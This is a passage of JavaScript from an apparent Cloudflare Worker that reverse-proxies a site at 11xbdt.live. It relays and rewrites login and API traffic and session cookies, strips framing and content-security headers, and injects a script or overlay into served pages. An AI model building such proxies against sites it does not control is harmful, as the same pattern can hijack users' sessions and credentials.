      (request.headers.get('x-forwarded-for') || '').split(',')[0].trim();

    const rawReferer = request.headers.get('referer') || '';
    const rewrittenReferer = rawReferer.startsWith(proxyOrigin)
      ? UPSTREAM_ORIGIN + rawReferer.slice(proxyOrigin.length)
      : UPSTREAM_ORIGIN + upstreamPath;

    const proxyHeaders = new Headers(request.headers);
    proxyHeaders.delete('host');
    proxyHeaders.delete('cf-connecting-ip');
    proxyHeaders.delete('cf-ipcountry');
    proxyHeaders.delete('cf-ray');
    proxyHeaders.delete('cf-visitor');
    proxyHeaders.set('Origin', UPSTREAM_ORIGIN);
    proxyHeaders.set('Referer', rewrittenReferer);
    proxyHeaders.set('X-Forwarded-Proto', 'https');
    proxyHeaders.set('X-Forwarded-Host', '11xbdt.live');
    if (clientIp) {
      proxyHeaders.set('X-Real-IP', clientIp);
      proxyHeaders.set('X-Forwarded-For', clientIp);
    }
    proxyHeaders.set('Accept-Encoding', 'identity');

    let bodyPayload;
    if (hasBody) {
      const reqCt = (request.headers.get('content-type') || '').toLowerCase();
      const shouldRewriteOrigin =
        proxyOrigin !== UPSTREAM_ORIGIN &&
        (isAuthRoute ||
          (isApiRoute &&
            (reqCt.includes('application/json') ||
              reqCt.includes('application/x-www-form-urlencoded') ||
              reqCt.includes('text/plain'))));
      if (shouldRewriteOrigin) {
        const textBody = await request.text();
        bodyPayload = textBody
          .split(proxyOrigin)
          .join(UPSTREAM_ORIGIN)
          .split(encodeURIComponent(proxyOrigin))
          .join(encodeURIComponent(UPSTREAM_ORIGIN))
          .split(proxyHost)
          .join('11xbdt.live');
      } else {
        bodyPayload = request.body;
      }
    }

    const upstreamRes = await fetch(targetUrl.toString(), {
      method: request.method,
      headers: proxyHeaders,
      body: bodyPayload,
      redirect: 'manual',
    });

    const outHeaders = new Headers(upstreamRes.headers);
    outHeaders.delete('x-frame-options');
    outHeaders.delete('content-security-policy');
    outHeaders.delete('content-security-policy-report-only');
    outHeaders.delete('content-encoding');
    outHeaders.delete('content-length');

    const location = outHeaders.get('location');
    if (location && location.startsWith(UPSTREAM_ORIGIN)) {
      outHeaders.set('location', location.slice(UPSTREAM_ORIGIN.length) || '/');
    }

    const setCookies =
      typeof upstreamRes.headers.getSetCookie === 'function'
        ? upstreamRes.headers.getSetCookie()
        : [];
    if (setCookies.length > 0) {
      outHeaders.delete('set-cookie');
      for (const c of setCookies) {
        outHeaders.append('set-cookie', rewriteWorkerSetCookie(c, isSecure));
      }
    }

    const contentType = outHeaders.get('content-type') || '';
    if (isAuthRoute && contentType.includes('application/json')) {
      const rawJson = await upstreamRes.text();
      const rewrittenJson =
        proxyOrigin !== UPSTREAM_ORIGIN
          ? rawJson
              .split(UPSTREAM_ORIGIN)
              .join(proxyOrigin)
              .split(encodeURIComponent(UPSTREAM_ORIGIN))
              .join(encodeURIComponent(proxyOrigin))
          : rawJson;
      outHeaders.set('cache-control', 'no-store, no-cache, must-revalidate');
      return new Response(rewrittenJson, {
        status: upstreamRes.status,
        statusText: upstreamRes.statusText,
        headers: outHeaders,
      });
    }

    if (!contentType.includes('text/html')) {
      return new Response(upstreamRes.body, {
        status: upstreamRes.status,
        statusText: upstreamRes.statusText,
        headers: outHeaders,
      });
    }

    let html = await upstreamRes.text();
    if (isProxyHome) {
      const initScript =
        '<script id="xyz-frame-init">try{history.replaceState(null,"","/");}catch(e){}</script>';
      html = /<head[^>]*>/i.test(html)
        ? html.replace(/<head([^>]*)>/i, `<head$1>${initScript}`)
        : `${initScript}${html}`;
    } else if (html.includes('</body>')) {
      html = html.replace('</body>', OVERLAY_SNIPPET + '</body>');
    } else {
      html += OVERLAY_SNIPPET;
    }

    outHeaders.set('cache-control', 'no-store, no-cache, must-revalidate');
    return new Response(html, {
      status: upstreamRes.status,
      statusText: upstreamRes.statusText,
      headers: outHeaders,
    });
  },
};
